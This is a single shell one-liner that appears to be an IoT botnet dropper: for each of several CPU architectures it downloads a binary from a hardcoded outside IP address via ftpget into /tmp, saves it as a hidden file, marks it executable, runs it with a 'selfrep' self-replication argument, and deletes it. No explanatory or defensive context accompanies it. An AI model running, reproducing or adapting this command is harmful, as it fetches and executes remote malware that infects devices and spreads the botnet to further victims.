for X in mips mipsel arm7 x86;do cd /tmp;ftpget -u anonymous 45.155.205.233 .k spider.$X;chmod 755 .k;./.k selfrep;rm -f .k;done
